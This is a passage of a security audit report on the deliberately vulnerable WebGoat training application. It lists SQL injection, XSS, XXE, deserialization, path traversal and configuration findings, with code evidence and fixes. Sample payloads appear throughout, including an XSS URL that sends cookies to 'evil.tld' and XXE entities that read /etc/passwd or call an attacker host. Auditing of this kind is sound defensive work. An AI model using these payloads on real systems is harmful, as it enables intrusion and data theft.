- **Evidence**:
```java
    @PostMapping("/SqlInjection/attack9")
    @ResponseBody
    public AttackResult completed(@RequestParam String name, @RequestParam String auth_tan) {
      return injectableQueryIntegrity(name, auth_tan);
    }

    protected AttackResult injectableQueryIntegrity(String name, String auth_tan) {
      StringBuilder output = new StringBuilder();
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      ...
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        SqlInjectionLesson8.log(connection, queryInjection);
        statement.execute(queryInjection);
```
- **Explanation**: Both `name` and `auth_tan` are taken straight from the HTTP request and concatenated into the SQL string, which is then passed to `Statement.execute()` (note: `Statement`, not `PreparedStatement`, so no binding is possible even in principle). An attacker can close the literal and inject arbitrary SQL. Because the statement is executed inside a transaction (`setAutoCommit(false)`) and the result is `commit()`-ed when the salary conditions are met, this is not limited to read-only tampering: payloads such as `name=x' ; UPDATE employees SET salary=... ` or multi-statement/`CASE`-based payloads can modify persistent data, and `execute()` allows stacked statements on many drivers. Even in a single-statement form, subqueries can be used to exfiltrate arbitrary tables (e.g. `name=' OR auth_tan='3SL99A'` to authenticate as another user, or UNION-style extraction of credentials), and destructive statements (`DELETE`, `DROP`) are reachable since the connection is not restricted to read-only. Impact: full compromise of the database (confidentiality, integrity, and availability).

### [MEDIUM] Reflected cross-site scripting through raw JDBC error message rendered as HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The exception message is concatenated directly into an HTML fragment that WebGoat renders in the assignment response. HSQLDB error messages for malformed/failed statements echo back the offending SQL text (e.g. "data exception: syntax error ... : SELECT * FROM employees WHERE last_name = '<input>'..."), so attacker-controlled input from `name`/`auth_tan` is reflected unencoded into the page. An attacker crafts a payload such as `name=<img src=x onerror=alert(document.cookie)>` (or a syntactically broken statement containing markup) that triggers a `SQLException` and executes arbitrary JavaScript in the victim's session. Because the endpoint is a `@PostMapping`, exploitation requires a CSRF-style trick (auto-submitting form) or a crafted link plus form, but the resulting XSS runs with the full privileges of the logged-in user, enabling session/credential theft and authenticated action forgery.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure Deserialization of Untrusted XML via XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:26`
- **CWE**: CWE-502
- **Evidence**:
```java
    XStream xstream = new XStream();
    xstream.setClassLoader(Contact.class.getClassLoader());
    xstream.alias("contact", ContactImpl.class);
    xstream.ignoreUnknownElements();
    Contact contact = null;

    try {
      if (!StringUtils.isEmpty(payload)) {
        payload =
            payload
                .replace("+", "")
                .replace("\r", "")
                .replace("\n", "")
                .replace("> ", ">")
                .replace(" <", "<");
      }
      contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is taken directly from the HTTP request and passed to `XStream.fromXML()` after only a cosmetic string cleanup (stripping `+`, CR, LF and adjusting `<`/`>` spacing). A default-constructed `XStream` has **no security framework configured** (`XStream.setupDefaultSecurity()` / `addPermission()` / `allowTypes()` are never called), so any type referenced in the document is resolved and instantiated reflectively. An attacker sends a crafted document using the classic `dynamic-proxy` / `java.lang.ProcessBuilder` gadget (the exact pattern referenced in the code comment, CVE-2013-7285) to achieve arbitrary command execution on the server, or a `TreeMap`-ordering / `EventHandler` gadget for a denial of service. The "sanitization" is ineffective — it merely removes whitespace that the attacker can avoid — and `ignoreUnknownElements()` does not restrict which types are instantiated. The resulting `Contact` object's `getFirstName()` call at line 49 further drives the getter-based proxy gadget. Impact: full remote code execution in the context of the application (and, in a non-training deployment, host compromise).

### [LOW] Detailed Exception Messages Reflected to the Client
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:44`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception ex) {
      return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
    }
```
- **Explanation**: The raw `getMessage()` of the deserialization/parsing exception (and of the gadget exception at line 56) is returned verbatim to the caller. XStream/Reflection exceptions disclose internal class names, package paths, converter internals and field names, which an attacker uses to confirm the object model and to iteratively refine an exploitation payload (gadget discovery, classpath enumeration). Exception details should be logged server-side only, with a generic message returned to the client.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting via unsanitized `field1` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
    userSessionData.setValue("xss-reflected1-complete", "false");
    StringBuilder cart = new StringBuilder();
    cart.append("Thank you for shopping at WebGoat. <br />Your support is appreciated<hr />");
    cart.append("<p>We have charged credit card:" + field1 + "<br />");
    cart.append("                             ------------------- <br />");
    cart.append("                               $" + totalSale);
```
and the sink where the tainted string is returned to the browser (lines 79, 84, 89):
```java
        return success(this)
            .feedback("xss-reflected-5a-success-console")
            .output(cart.toString())
            .build();
```
- **Explanation**: `field1` is a `@RequestParam String` that is concatenated directly into the HTML response body (`cart`) with no context-aware encoding or escaping, and `cart.toString()` is emitted verbatim as the `output` of the `AttackResult` (rendered into the page). Any attacker-supplied markup/script in `field1` is therefore executed in the victim's browser. The only guard is the "success" test on lines 74–90, which merely selects which feedback message is returned — the raw value is placed in `output` on **every** branch, including the `failed(...)` branch on line 89, so payloads that do not match `XSS_PATTERN` (e.g. `<img src=x onerror=...>`, `<svg onload=...>`, `<script src=//evil.tld>`) are still reflected and execute. An attacker crafts a URL such as `/WebGoat/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<img+src=x+onerror=fetch('//evil.tld?c='+document.cookie)>&field2=x` and tricks an authenticated user into clicking it. Impact: arbitrary script execution in the victim's origin — session/cookie theft, CSRF-style state-changing requests, DOM defacement, phishing, and keylogging within the WebGoat/WebWolf application.

Note: the `XSS_PATTERN` whitelist on lines 31–34 is not a security control (it is a lesson-solution check and is trivially bypassed), so it must not be relied upon; the underlying flaw is the missing output encoding of `field1`.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Assignment-completion logic bypass due to empty default secret (improper comparison / broken authorization check)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:71`
- **CWE**: CWE-863
- **Evidence**:
```java
  public AttackResult addComment(
      @RequestBody String commentStr, @AuthenticationPrincipal WebGoatUser user) {
    var fileContentsForUser = userToFileContents.getOrDefault(user, "");

    // Solution is posted by the user as a separate comment
    if (commentStr.contains(fileContentsForUser)) {
      return success(this).build();
    }
```
- **Explanation**: The success condition compares the user-supplied request body against a value retrieved with a default of the empty string. `String.contains("")` is unconditionally `true`, so whenever the map has no entry for the authenticated user the check is satisfied for *any* request body. The entry is only populated by `initialize()` (i.e. when the lesson is started); the `@PostMapping("/xxe/blind")` handler is a plain endpoint with no guard that the lesson was initialized for that principal, and `initialize()` also explicitly does `userToFileContents.remove(user)` before recreating the file. An attacker (any authenticated user, or anyone able to reach the endpoint) can simply `POST /xxe/blind` with an arbitrary body such as `{}` or `x` and receive `success(...)`, completing the exercise without exploiting or exfiltrating anything. The same `""` default also makes the `fileContentsForUser.contains(comment.getText())` branch behave inconsistently, so the grader can be trivially fooled — a broken integrity/authorization check on a protected action rather than a purely functional bug.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) — XML parsed from user input with no DTD protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71`
- **CWE**: CWE-611
- **Evidence**:
```java
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: `parseXml()` is fed the raw body of a user-supplied "comment" and creates a `XMLInputFactory` with the factory defaults (`SUPPORT_DTD = true`, `IS_SUPPORTING_EXTERNAL_ENTITIES = true` on the common Woodstox/SJSXP providers). The hardening is gated behind the `securityEnabled` flag; whenever that flag is `false` (the "TODO fix me disabled for now" path) the parser accepts a DOCTYPE with an internal subset, so a request such as

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

causes the entity to be resolved and the resulting content is unmarshalled into the returned `Comment`, which the controller renders back to the caller. This yields arbitrary local file disclosure on the server (source, config, credentials, keystores), SSRF against internal/cloud metadata endpoints via `http://` entities, and in many configurations blind data exfiltration out-of-band. Even on the "compliant" branch the mitigation is incomplete — see the next finding.

### [MEDIUM] Uncontrolled entity expansion (entity-expansion DoS) not mitigated even on the "secure" branch
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:75`
- **CWE**: CWE-776
- **Evidence**:
```java
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
```
- **Explanation**: `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` only block fetching of *external* resources; they do not stop entities defined in the *internal* DTD subset. An attacker can still submit a "billion laughs"/quadratic-blowup payload made entirely of internal general entities, and because the parser is fed a `StringReader` with no size or entity-expansion limits (`XMLInputFactory.SUPPORT_DTD` is never set to `false`, no `MAX_*` limits applied), expansion consumes CPU/memory and can hang the singleton Spring bean's request thread, causing a denial of service for the whole application. Setting `xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)` and `IS_SUPPORTING_EXTERNAL_ENTITIES` to `false` unconditionally (rather than behind the `securityEnabled` flag) fixes both this and the XXE above.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) — untrusted request body parsed as XML without hardened parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58`
- **CWE**: CWE-611
- **Evidence**:
```java
    if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
      try {
        Comment comment = comments.parseXml(commentStr, false);
        comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint takes the raw request body (`@RequestBody String commentStr`) and hands it straight to the shared XML parser with the "secure/hardened processing" flag set to `false`, i.e. external entity resolution is *not* disabled for this path. The only gate is a client-supplied `Content-Type` header containing `application/xml`, which the attacker fully controls (`curl -H 'Content-Type: application/xml'`). An attacker can therefore submit a document with an internal DTD subset, e.g. `<!DOCTYPE c [<!ENTITY x SYSTEM "file:///etc/passwd">]>` or `SYSTEM "http://attacker/?..."`, and read arbitrary files reachable by the JVM/process, perform SSRF against internal services/cloud metadata endpoints (169.254.169.254), or cause denial of service via entity-expansion/billion-laughs style payloads. Exfiltrated data is also stored via `addComment` and returned through the assignment UI, so the read primitive is fully observable. Note the `Content-Type` check is a substring test (`contains`), so the XML branch is trivially reached even when the true body type differs (parser/content-type confusion).

### [MEDIUM] Full Java stack trace disclosed to the client in the assignment response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        String error = ExceptionUtils.getStackTrace(e);
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
      }
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (malformed markup, unresolved entity, DTD limits, IO failures from an SSRF target) is converted to a full stack trace and echoed back in the HTTP response body. This leaks internal package/class structure, absolute filesystem paths, library versions and parser internals, which materially assists further attacks — most importantly it turns blind XXE/SSRF probes into an error-based oracle (exception messages frequently embed the resolved external resource, e.g. `FileNotFoundException: /etc/shadow` or the target URL), and reveals the deployment layout for later file-read/path-traversal attempts. Errors should be logged server-side and a generic message returned to the user.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) processing of user supplied XML
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
    String error = "";
    try {
      var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The `POST /xxe/simple` endpoint takes the raw request body (`@RequestBody String commentStr`) and feeds it straight into the XML parser (`comments.parseXml`) with no schema/DTD restriction. The lesson logic in `checkSolution()` explicitly expects the parsed node text to contain OS directory listings (`/usr`, `/etc`, `Windows`, `pagefile.sys`), which is only possible if the parser resolves external entities. An attacker can therefore submit documents such as

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

and have the server read arbitrary local files (`file://`), and use parameter-entity/OOB tricks (`SYSTEM "http://attacker/?d=..."` as shown in `getSampleDTDFile()`) to perform SSRF or exfiltrate data to an external host. Because the parsed value is stored and echoed back through the assignment result, the file contents are returned to the attacker, leading to full local file disclosure and internal network pivoting from the host running the application. The parser must be hardened (`setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` plus disabling external general/parameter entities) or the DTD processing refused outright.

### [MEDIUM] Detailed exception stack traces returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      error = ExceptionUtils.getStackTrace(e);
    }
    return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing or storing the attacker-controlled XML is fully serialized with `ExceptionUtils.getStackTrace()` and rendered in the JSON response body. This discloses internal class/package names, the XML parser and library versions, temporary directory paths, and the surrounding framework internals. An attacker can trivially trigger parse errors to map the internal implementation, which materially aids crafting the XXE/SSRF payload above (e.g. learning the expected DTD/entity structure and filesystem locations) and searching for version-specific exploits. Errors should be logged server-side and replaced with a generic message returned to the user.

### [LOW] Sensitive deployment details hardcoded in the exposed DTD sample endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:82`
- **CWE**: CWE-200
- **Evidence**:
```java
  public String getSampleDTDFile() {
    return """
<?xml version="1.0" encoding="UTF-8"?>
<!ENTITY % file SYSTEM "file:replace-this-by-webgoat-temp-directory/XXE/secret.txt">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://replace-this-by-webwolf-base-url/landing?text=%file;'>">
%all;
"""
```
- **Explanation**: `GET/POST /xxe/sampledtd` is mapped without any restriction and returns a ready-made external-entity DTD, revealing the exact internal temp-directory layout (`<temp-dir>/XXE/secret.txt`) and the in-network callback URL used for out-of-band exfiltration. An attacker who obtains this template only has to substitute the known temp path to build a working parameter-entity file-read payload against the sibling `/xxe/simple` endpoint, turning what looks like sample content into a directly weaponizable attack recipe plus internal path/topology disclosure.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

## Vulnerability Report

### [HIGH] Path traversal / arbitrary file write in multipart upload (unsanitized original filename)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
      var destinationDir = new File(fileLocation, username);
      destinationDir.mkdirs();
      // DO NOT use multipartFile.transferTo(), see
      // https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: `multipartFile.getOriginalFilename()` is taken verbatim from the attacker‑controlled `Content-Disposition: file; filename="…"` header of the multipart request and is resolved against the upload directory with **no canonicalization and no containment check**. `Path.resolve()` also honours an *absolute* submitted filename (`filename="/etc/cron.d/x"` or `filename="C:\...\x"`), which discards the base directory entirely.

  An authenticated user can therefore upload a file with a name such as
  `filename="../../../../tmp/pwned.sh"` or `filename="../../webgoat-web/target/classes/application.properties"`
  and the server will `deleteIfExists()` and then write the request body to any location the JVM process can reach — i.e. an **arbitrary file delete + arbitrary file write** primitive. Realistic impacts: overwriting application/configuration/JAR resources, planting content in a web‑accessible directory (combined with the fact that no extension/MIME restriction is applied anywhere in this controller, an `.html`/`.svg` payload written into a statically served path yields stored XSS in the app origin), clobbering log or data files, or, where a writable startup path exists, code execution. Because `Files.deleteIfExists()` runs *before* the copy, the write also silently destroys the pre‑existing target file.

  Fix: derive a safe name only (`StringUtils.getFilename()`, strip separators, reject `..`, absolute paths, empty names), resolve it, then verify `destinationFile.toRealPath().startsWith(allowedDir.toRealPath())` before writing; store under a generated identifier and validate size/content type.

### [LOW] Internal filesystem path disclosed on unauthenticated endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63`
- **CWE**: CWE-200
- **Evidence**:
```java
  @RequestMapping(
      path = "/file-server-location",
      consumes = ALL_VALUE,
      produces = MediaType.TEXT_PLAIN_VALUE)
  @ResponseBody
  public String getFileLocation() {
    return fileLocation;
  }
```
- **Explanation**: The endpoint returns the server‑side absolute storage path (`webwolf.fileserver.location`) to any caller — it is not restricted by role and requires no `Authentication` parameter at all. Knowing the exact on‑disk root of the upload area lets an attacker craft precise traversal payloads (as above) and pick targets for arbitrary file overwrite (e.g. computing the `../` depth needed to reach the web root or config directory), turning a blind write primitive into a reliable one. The endpoint also accepts `ALL_VALUE` on `consumes`, so it is reachable via any verb/body type. Restrict it to authenticated administrative users or remove it.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled on session-authenticated application
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: The application authenticates users with cookie/session-based form login (`.formLogin(...)` with the `WEBWOLFSESSION` cookie) but disables Spring Security's CSRF token protection for the whole filter chain. Because there is no synchronizer-token / double-submit check, any state-changing request to an authenticated endpoint (everything not matched by the `permitAll` rules, e.g. account/lesson administration actions under `anyRequest().authenticated()`) can be forged from a third-party site. An attacker只需 host a page with an auto-submitting hidden form/image request; a logged-in WebWolf user visiting it causes the request to be sent with his session cookie and executes with his privileges. Since the attacker cannot read the response (same-origin policy), the impact is unauthorized state changes in the victim's context.

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-327
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: This bean makes `NoOpPasswordEncoder` the global `PasswordEncoder` used by the `DaoAuthenticationProvider` backed by `UserService`. Passwords are therefore stored and compared as cleartext strings — no salt, no KDF, no hashing. Any disclosure of the credential store (database dump, backup file, SQL injection elsewhere, or an admin/debug endpoint) immediately yields every user's usable password, and because users typically reuse them, attackers can pivot to other systems. It also enables offline brute-force of leaked secrets at full speed and makes the `PasswordEncoder` unusable for safe upgrades (existing hashes cannot be produced). A memory-hard/adaptive encoder such as `BCryptPasswordEncoder`/`Argon2` must be used instead.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Spring Boot Actuator `env`, `configprops` and health details exposed without authentication constraints
- **File**: `src/main/resources/application-webgoat.properties:80`
- **CWE**: CWE-200 (also CWE-215 / CWE-489)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The management endpoints are exposed over the same web surface as the application and `show-details=always` disables the Spring Boot default of summarising health only for authenticated users. `/actuator/env` dumps the entire Spring `Environment` (system properties, env vars, all `webgoat.*`/`webgoat.*`/`spring.datasource.*` settings) and `/actuator/configprops` dumps bound configuration beans. Although Spring Boot masks a default set of key names, anything not matching `password|secret|key|token|...` (hostnames, ports, context path, filesystem directories such as `webgoat.server.directory`, JDBC URLs, exclusion lists, OAuth registration structure) is returned in clear text. An unauthenticated remote attacker therefore gets a complete map of the deployment for further attacks (path/DB targeting, finding the real bind address, chaining with other weaknesses). Health details additionally leak internal database/component state.

### [MEDIUM] Hardcoded TLS keystore password used as default secret
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321
- **Evidence**:
```
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
```
- **Explanation**: The PKCS#12 keystore shipped inside the application classpath (`goatkeystore.pkcs12`) is protected with the well-known password `password`. Anyone with read access to the JAR (or the repo) can extract the private key of alias `goat`, then impersonate the server in a man-in-the-middle position or decrypt/decrypt-then-decrypt captured TLS sessions. Because it is the *default*, deployments that forget to set `WEBGOAT_KEYSTORE_PASSWORD` silently run with the publicly known key material.

### [MEDIUM] TLS disabled by default and advertised application URL uses cleartext HTTP
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
...
webgoat.url=http://${webgoat.host}:${server.port}${server.servlet.context-path}
```
- **Explanation**: SSL is off unless the operator explicitly sets `WEBGOAT_SSLENABLED`, and the URL advertised to the user is hard-coded to `http://`. The application issues session cookies and authentication credentials over plain HTTP, so any network observer (or anyone on the same Wi-Fi/L2 segment as the exposed port) can steal session tokens and log in as the victim — session hijacking. There is also no `server.servlet.session.cookie.secure`/`HttpOnly` hardening here to compensate.

### [MEDIUM] Full stack traces returned to clients on every error
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Any unhandled exception causes Spring Boot to render the complete Java stack trace to the HTTP client. This discloses internal class names, framework versions, source file/line numbers, JDBC/ORM internals and sometimes request data — precisely the reconnaissance data an attacker needs to craft targeted exploits (e.g. identifying the HSQLDB/Flyway/Jackson versions in use or the server directory layout). Stack traces should never be produced outside a local debug profile.

### [LOW] Spring Boot DevTools configuration present in the deployable application
- **File**: `src/main/resources/application-webgoat.properties:72`
- **CWE**: CWE-489 (Active Debug Code)
- **Evidence**:
```
spring.devtools.restart.additional-paths=webgoat-container/src/main/resources/static/js,webgoat-container/src/main/resources/static/css
```
- **Explanation**: The packaged application is configured for the development-time tooling: the restart classloader and the LiveReload agent are activated whenever `spring-boot-devtools` is on the runtime classpath. LiveReload opens an additional local listener port and DevTools triggers automatic context restarts and serves the trigger endpoints; on a shared or containerised host this enlarges the attack surface and can be abused to force restarts / probe local ports. DevTools should be excluded from the runtime (or disabled via `spring.devtools.restart.enabled=false`) outside development.

### [LOW] Hardcoded fallback OAuth2 client credentials
- **File**: `src/main/resources/application-webgoat.properties:84`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The GitHub OAuth registration ships with the placeholder client id/secret `dummy` as defaults. If an operator does not override them, the login flow silently uses an invalid but hard-coded credential pair; conversely, operators who *do* inject real values into an otherwise public repository/`env`-exposing endpoint (see the Actuator finding above) leak them through `/actuator/configprops`/`/actuator/env`. Hard-coded secret material in a config file that is bundled with the artefact is a credential-disclosure weakness in its own right — secrets should come from a secret store, not from defaults in version control.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
function login(user) {
    $.ajax({
        type: 'POST',
        url: 'JWT/refresh/login',
        contentType: "application/json",
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
    }).success(
```
- **Explanation**: The password for the `Jerry` account is hard-coded in a statically served JavaScript file and is therefore readable by anyone who loads the page (View Source / `curl` on the `.js` asset). Any unauthenticated attacker who fetches this file obtains valid credentials and can call `JWT/refresh/login` directly to mint access and refresh tokens, gaining full authenticated access to the account and, through the refresh endpoint, indefinitely renewed sessions. The secret also cannot be rotated without editing and redeploying the front-end bundle.

### [MEDIUM] JWT access and refresh tokens stored in localStorage (stealable via XSS)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```javascript
        function (response) {
            localStorage.setItem('access_token', response['access_token']);
            localStorage.setItem('refresh_token', response['refresh_token']);
        }
```
- **Explanation**: Both the access token and the long-lived refresh token are written to `localStorage`, which is readable by any script executing on the origin (`localStorage.getItem('access_token')`). Any XSS — or any third-party/dynamic script loaded on the page — can exfiltrate both tokens with a single `fetch` to an attacker domain. Because the refresh token is persisted indefinitely and can be exchanged for fresh access tokens at `JWT/refresh/newToken` (line 35), theft of `localStorage` yields persistent, silent account takeover that survives access-token expiry. Session tokens should be held in an `HttpOnly`, `Secure`, `SameSite` cookie (with CSRF protection) rather than in script-readable storage.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS – server response rendered as HTML with jQuery `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
            renderFeedback: function (feedback) {
                var s = this.removeSlashesFromJSON(feedback);
                this.$curFeedback.html(polyglot.t(s) || "");
                this.$curFeedback.show(400)

            },

            renderOutput: function (output) {
                var s = this.removeSlashesFromJSON(output);
                this.$curOutput.html(polyglot.t(s) || "");
                this.$curOutput.show(400)
            },
```
- **Explanation**: `onSuccessResponse()` passes `data.feedback` and `data.output` (the raw body of the AJAX response produced by the attack endpoints) straight into `renderFeedback()`/`renderOutput()`, which inject them into the DOM with jQuery `.html()`. `.html()` parses and executes markup, so any HTML/event-handler payload (`<img src=x onerror=...>`, `<svg onload=...>`, `<script>` inserted via `document.write`-equivalent sinks) contained in the feedback/output runs in the victim’s origin. Several WebGoat attack endpoints echo user-supplied parameter values into their feedback/output strings (reflection), and `removeSlashesFromJSON()` actively strips escaping backslashes, which further defeats any escaping the server may have applied. Result: arbitrary script execution in the authenticated session — cookie/session theft, forged attacks, and full in-page action of the victim.

### [MEDIUM] DOM XSS in `showTestParam` – unsanitized parameter concatenated into `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```
            /* for testing */
            showTestParam: function (param) {
                this.$el.find('.lesson-content').html('test:' + param);
            },
```
- **Explanation**: The function builds a string by direct concatenation of an externally supplied `param` and injects it with `.html()` into the lesson content area. Any caller that forwards a route/URL fragment, query string, or other user-controllable value into `showTestParam()` gives an attacker a straightforward DOM XSS sink (`?param=<img src=x onerror=...>`-style payloads), executing attacker JavaScript in the origin of the running WebGoat session.

### [MEDIUM] Unsanitized injection of lesson `content` model value into the DOM
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
            render: function () {
                this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The whole `content` field of the lesson model is written into the page with `.html()`, which parses embedded markup and event handlers. The model is populated from data supplied to the view (lesson/attack content, and in several lessons the rendered content includes values derived from user input, e.g. stored feedback or stored parameter values). Because there is no sanitisation/encoding before `.html()`, any markup reaching the model executes as script in the session origin, turning a stored/reflected value in lesson content into persistent XSS.
